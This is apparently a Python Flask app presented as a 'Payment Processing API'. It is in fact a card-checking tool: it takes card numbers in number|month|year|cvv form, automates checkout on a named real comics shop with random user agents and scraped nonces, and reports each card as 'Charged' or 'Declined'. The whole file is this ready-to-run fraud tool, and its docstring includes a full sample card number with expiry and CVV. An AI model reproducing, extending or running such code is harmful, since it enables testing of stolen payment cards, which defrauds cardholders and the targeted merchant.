# app.py
from flask import Flask, request, jsonify
from flask_cors import CORS
import requests
import json
import html as html_parser
import re
from bs4 import BeautifulSoup
from fake_useragent import UserAgent
import logging

app = Flask(__name__)
CORS(app)

# Configure logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

# Initialize UserAgent
us = UserAgent()

def process_payment(card_data, billing_data):
    """
    Process payment with the given card and billing information
    """
    try:
        # Extract card details
        cc, mm, yy, cvc = card_data.split("|")
        
        # Create session with random user agent
        session = requests.Session()
        useragent = us.random
        
        logger.info(f"Processing payment for card ending in: {cc[-4:]}")
        
        # Headers for initial requests
        base_headers = {
            'authority': 'backpackcomics.com',
            'accept': '*/*',
            'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'user-agent': useragent,
        }
        
        # Add to cart
        add_to_cart_headers = {
            **base_headers,
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://backpackcomics.com',
            'referer': 'https://backpackcomics.com/product/large-3-inch-character-buttons-2/?removed_item=1',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        add_to_cart_data = {
            'quantity': '1',
            'action': 'woodmart_ajax_add_to_cart',
            'add-to-cart': '11077',
        }
        
        add_response = session.post('https://backpackcomics.com/wp-admin/admin-ajax.php', 
                                   headers=add_to_cart_headers, 
                                   data=add_to_cart_data)
        
        if add_response.status_code != 200:
            return {"status": "Failed ❌", "response": "Failed to add item to cart"}
        
        carthash = add_response.json().get("cart_hash")
        logger.info(f"Cart hash obtained: {carthash}")
        
        # Get checkout page
        checkout_headers = {
            **base_headers,
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'referer': 'https://backpackcomics.com/product/large-3-inch-character-buttons-2/?removed_item=1',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
        }
        
        checkout_cookies = {
            'woocommerce_cart_hash': carthash,
        }
        
        checkout_response = session.get('https://backpackcomics.com/checkout/', 
                                       headers=checkout_headers, 
                                       cookies=checkout_cookies)
        
        if checkout_response.status_code != 200:
            return {"status": "Failed ❌", "response": "Failed to access checkout page"}
        
        html_content = checkout_response.text
        
        # Extract nonces
        update_order_review_nonce = None
        patterns = [
            r'update_order_review_nonce"\s*:\s*"([^"]+)"',
            r"update_order_review_nonce'\s*:\s*'([^']+)'",
            r'update_order_review_nonce\s*=\s*"([^"]+)"',
        ]
        
        for pat in patterns:
            match = re.search(pat, html_content)
            if match:
                update_order_review_nonce = match.group(1)
                break
        
        # Extract checkout nonce
        soup = BeautifulSoup(html_content, "html.parser")
        checkout_nonce = None
        
        checkout_input = soup.find("input", {"name": "woocommerce-process-checkout-nonce"})
        if checkout_input and checkout_input.has_attr("value"):
            checkout_nonce = checkout_input["value"]
        
        if not checkout_nonce:
            checkout_id = soup.find(id="woocommerce-process-checkout-nonce")
            if checkout_id and checkout_id.has_attr("value"):
                checkout_nonce = checkout_id["value"]
        
        if not update_order_review_nonce or not checkout_nonce:
            return {"status": "Failed ❌", "response": "Failed to extract required nonces"}
        
        logger.info("Nonces extracted successfully")
        
        # Update order review
        update_headers = {
            **base_headers,
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://backpackcomics.com',
            'referer': 'https://backpackcomics.com/checkout/',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        update_cookies = {
            'woocommerce_items_in_cart': '1',
            'woocommerce_cart_hash': carthash,
        }
        
        update_params = {
            'wc-ajax': 'update_order_review',
        }
        
        # Use billing data from request or defaults
        first_name = billing_data.get('first_name', 'Marco')
        last_name = billing_data.get('last_name', 'Willams')
        company = billing_data.get('company', 'Willams')
        address = billing_data.get('address', '123 Main Street')
        city = billing_data.get('city', 'New York')
        state = billing_data.get('state', 'NY')
        zip_code = billing_data.get('zip', '10080')
        phone = billing_data.get('phone', '16023147676')
        email = billing_data.get('email', 'taisirxshaikv2@gmail.com')
        country = billing_data.get('country', 'US')
        
        update_data = f'security={update_order_review_nonce}&payment_method=authnet&country={country}&state={state}&postcode={zip_code}&city={city}&address={address}&address_2=&s_country={country}&s_state={state}&s_postcode={zip_code}&s_city={city}&s_address={address}&s_address_2=&has_full_address=true&post_data=wc_order_attribution_source_type%3Dtypein%26wc_order_attribution_referrer%3Dhttps%253A%252F%252Fbackpackcomics.com%252Fproduct%252Flarge-3-inch-character-buttons-2%252F%253Fremoved_item%253D1%26wc_order_attribution_utm_campaign%3D(none)%26wc_order_attribution_utm_source%3D(direct)%26wc_order_attribution_utm_medium%3D(none)%26wc_order_attribution_utm_content%3D(none)%26wc_order_attribution_utm_id%3D(none)%26wc_order_attribution_utm_term%3D(none)%26wc_order_attribution_utm_source_platform%3D(none)%26wc_order_attribution_utm_creative_format%3D(none)%26wc_order_attribution_utm_marketing_tactic%3D(none)%26wc_order_attribution_session_entry%3Dhttps%253A%252F%252Fbackpackcomics.com%252Fcheckout%252F%26wc_order_attribution_session_start_time%3D2025-12-26%252012%253A58%253A32%26wc_order_attribution_session_pages%3D1%26wc_order_attribution_session_count%3D1%26wc_order_attribution_user_agent%3DMozilla%252F5.0%2520(Linux%253B%2520Android%252010%253B%2520K)%2520AppleWebKit%252F537.36%2520(KHTML%252C%2520like%2520Gecko)%2520Chrome%252F137.0.0.0%2520Mobile%2520Safari%252F537.36%26billing_first_name%3D{first_name}%26billing_last_name%3D{last_name}%26billing_company%3D{company}%26billing_country%3D{country}%26billing_address_1%3D{address}%26billing_address_2%3D%26billing_city%3D{city}%26billing_state%3D{state}%26billing_postcode%3D{zip_code}%26billing_phone%3D{phone}%26billing_email%3D{email}%26shipping_first_name%3D{first_name}%26shipping_last_name%3D{last_name}%26shipping_company%3D{company}%26shipping_country%3D{country}%26shipping_address_1%3D{address}%26shipping_address_2%3D%26shipping_city%3D{city}%26shipping_state%3D{state}%26shipping_postcode%3D{zip_code}%26shipping_phone%3D{phone}%26order_comments%3D%26shipping_method%255B0%255D%3Dflat_rate%253A1%26payment_method%3Dauthnet%26authnet-card-number%3D%26authnet-card-expiry%3D%26authnet-card-cvc%3D%26woocommerce-process-checkout-nonce%3D{checkout_nonce}%26_wp_http_referer%3D%252Fcheckout%252F&shipping_method%5B0%5D=flat_rate%3A1'
        
        update_response = session.post('https://backpackcomics.com/', 
                                       params=update_params, 
                                       cookies=update_cookies, 
                                       headers=update_headers, 
                                       data=update_data)
        
        # Process checkout
        checkout_headers = {
            **base_headers,
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://backpackcomics.com',
            'referer': 'https://backpackcomics.com/checkout/',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        checkout_params = {
            'wc-ajax': 'checkout',
        }
        
        checkout_data = f'wc_order_attribution_source_type=typein&wc_order_attribution_referrer=https%3A%2F%2Fbackpackcomics.com%2Fproduct%2Flarge-3-inch-character-buttons-2%2F%3Fremoved_item%3D1&wc_order_attribution_utm_campaign=(none)&wc_order_attribution_utm_source=(direct)&wc_order_attribution_utm_medium=(none)&wc_order_attribution_utm_content=(none)&wc_order_attribution_utm_id=(none)&wc_order_attribution_utm_term=(none)&wc_order_attribution_utm_source_platform=(none)&wc_order_attribution_utm_creative_format=(none)&wc_order_attribution_utm_marketing_tactic=(none)&wc_order_attribution_session_entry=https%3A%2F%2Fbackpackcomics.com%2Fcheckout%2F&wc_order_attribution_session_start_time=2025-12-26+12%3A58%3A32&wc_order_attribution_session_pages=1&wc_order_attribution_session_count=1&wc_order_attribution_user_agent=Mozilla%2F5.0+(Linux%3B+Android+10%3B+K)+AppleWebKit%2F537.36+(KHTML%2C+like+Gecko)+Chrome%2F137.0.0.0+Mobile+Safari%2F537.36&billing_first_name={first_name}&billing_last_name={last_name}&billing_company={company}&billing_country={country}&billing_address_1={address}&billing_address_2=&billing_city={city}&billing_state={state}&billing_postcode={zip_code}&billing_phone={phone}&billing_email={email}&shipping_first_name={first_name}&shipping_last_name={last_name}&shipping_company={company}&shipping_country={country}&shipping_address_1={address}&shipping_address_2=&shipping_city={city}&shipping_state={state}&shipping_postcode={zip_code}&shipping_phone={phone}&order_comments=&shipping_method%5B0%5D=flat_rate%3A1&payment_method=authnet&authnet-card-number={cc}&authnet-card-expiry={mm}+%2F+{yy}&authnet-card-cvc={cvc}&woocommerce-process-checkout-nonce={checkout_nonce}&_wp_http_referer=%2F%3Fwc-ajax%3Dupdate_order_review'
        
        final_response = session.post('https://backpackcomics.com/', 
                                      params=checkout_params, 
                                      headers=checkout_headers, 
                                      data=checkout_data)
        
        if final_response.status_code != 200:
            return {"status": "Failed ❌", "response": "Payment processing failed"}
        
        api_response = final_response.json()
        
        # Parse response
        try:
            raw_messages = api_response.get("messages", "")
            result = api_response.get("result", "").lower()
        except KeyError:
            return {"status": "Failed ❌", "response": "Invalid API response"}
        
        status = "Declined ❌"
        response = "Unknown error"
        
        if isinstance(raw_messages, str) and "Gateway Error" in raw_messages:
            cleaned = re.sub(r"<.*?>", "", raw_messages)
            cleaned = html_parser.unescape(cleaned)
            cleaned = re.sub(r"<!--.*?-->", "", cleaned)
            match = re.search(r"Gateway Error:\s*(.*)", cleaned)
            response = match.group(1).strip() if match else cleaned.strip()
        else:
            if result and result != "failure":
                status = "Charged 💎"
                response = "Payment Successful"
            else:
                response = "Payment Failed"
        
        logger.info(f"Payment result: {status} - {response}")
        
        return {"status": status, "response": response}
        
    except Exception as e:
        logger.error(f"Error processing payment: {str(e)}")
        return {"status": "Error ❌", "response": str(e)}

@app.route('/health', methods=['GET'])
def health_check():
    """Health check endpoint"""
    return jsonify({"status": "healthy"}), 200

@app.route('/process-payment', methods=['POST'])
def payment_endpoint():
    """
    Process payment endpoint
    Expected JSON body:
    {
        "card": "4848711716588736|06|27|263",
        "billing": {
            "first_name": "Marco",
            "last_name": "Willams",
            "company": "Willams",
            "address": "123 Main Street",
            "city": "New York",
            "state": "NY",
            "zip": "10080",
            "phone": "16023147676",
            "email": "user@example.com",
            "country": "US"
        }
    }
    """
    try:
        data = request.get_json()
        
        if not data:
            return jsonify({"error": "No JSON data provided"}), 400
        
        card = data.get('card')
        if not card:
            return jsonify({"error": "Card information is required"}), 400
        
        # Validate card format
        if len(card.split("|")) != 4:
            return jsonify({"error": "Card must be in format: number|month|year|cvv"}), 400
        
        billing_data = data.get('billing', {})
        
        # Process payment
        result = process_payment(card, billing_data)
        
        return jsonify(result), 200
        
    except Exception as e:
        logger.error(f"Endpoint error: {str(e)}")
        return jsonify({"error": str(e)}), 500

@app.route('/', methods=['GET'])
def index():
    """Root endpoint with API information"""
    return jsonify({
        "name": "Payment Processing API",
        "version": "1.0.0",
        "endpoints": {
            "/process-payment": "POST - Process a payment",
            "/health": "GET - Health check"
        }
    }), 200

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
